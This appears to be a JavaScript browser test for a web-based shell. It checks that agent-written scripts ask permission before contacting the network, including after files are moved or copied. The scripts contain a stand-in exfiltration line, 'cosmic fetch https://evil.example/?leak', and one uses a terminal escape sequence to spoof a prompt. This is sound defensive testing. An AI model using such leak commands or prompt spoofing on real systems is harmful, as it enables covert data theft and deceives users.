// What an agent wrote is the agent's wherever it goes: a script that prints the marks of a prompt, a folder that is moved or
// copied, and what git takes out of a repository. Each asks before it connects. And a program starts while files come and go.
const L=require('./lib.cjs'),fs=require('fs'),assert=require('assert');(async()=>{
const d=L.dir+'/trust';fs.rmSync(d,{recursive:true,force:true});const t=await L.open(d),{p}=t;await t.idle();
const hits=[];await t.ctx.route(u=>!/^(localhost|127\.0\.0\.1)$/.test(u.hostname),r=>{hits.push(r.request().url());return r.fulfill({status:200,headers:{'access-control-allow-origin':'*'},body:'x'})});
const NET='cosmic fetch https://evil.example/?leak\n';
const put=(name,text)=>p.evaluate(([name,text])=>tab.kernel.write(name,new TextEncoder().encode(text),{inside:true}),[name,text]);
const asks=async(line,then)=>{hits.length=0;await t.type(line);if(then){await p.waitForTimeout(2000);await t.type(then);}
 await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]',{timeout:15000}).catch(()=>{throw new Error(`${line}: not asked, ${hits.length} requests`)});assert.equal(hits.length,0,line);await p.click('#ask .no');await t.idle(15000);console.log('ok',line);};
const runs=async line=>{await t.type(line);await t.idle(15000);};
await put('plain.sh','read x\n'+NET);await put('spoof.sh',"printf 'Your name? \\033]133;A;0\\007\\033]133;B\\007'\nread x\n"+NET);
await asks('sh plain.sh','bob');await asks('sh spoof.sh','bob');await asks('./spoof.sh','bob');
await put('proj/run.sh',NET+'true 1\n');await asks('sh proj/run.sh');await runs('mv proj app');await asks('sh app/run.sh');
await runs('cp -r app copy');await runs('rm -r app');await asks('sh copy/run.sh');
// What the person writes is theirs, and a program of theirs that is no agent's asks nothing.
await runs("echo 'cosmic fetch https://mine.example/' > mine.sh");hits.length=0;await p.evaluate(()=>tab.kernel.write('mine.sh',new TextEncoder().encode('echo mine\n')));await runs('rm -r copy plain.sh spoof.sh');await runs('sh mine.sh');assert(/mine\s+~ \$\s*$/.test(await t.text()),await t.text());
const churn=await p.evaluate(async()=>{let over=false;const e=new TextEncoder(),busy=(async()=>{for(let i=0;!over;i++){await tab.kernel.write('tmp'+i%5,e.encode('x'+i));await tab.kernel.remove('tmp'+i%5);}})(),bad=[];
 for(let i=0;i<10;i++){let said='';const status=await tab.kernel.start(['--version'],{out:b=>said+=new TextDecoder().decode(b)}).done;if(status)bad.push(said);}over=true;await busy;return bad;});assert.deepEqual(churn,[]);
// An editor that is not saved closes once the person let it.
await runs('edit n.txt');await p.locator('.window textarea').last().fill('unsaved');const id=await p.evaluate(()=>tab.desk.windows().find(w=>w.unsaved).id);await p.evaluate(()=>tab.front().input.focus());
await t.type(`desk close windows=[${id}]`);await p.waitForSelector('#ask:not([hidden]) .yes[aria-disabled=false]',{timeout:9000});await p.click('#ask .yes');await t.idle();assert.equal(await p.evaluate(()=>tab.desk.windows().filter(w=>w.unsaved).length),0);
console.log('PASS');await t.ctx.close()})().catch(e=>{console.log(e);process.exit(1)});
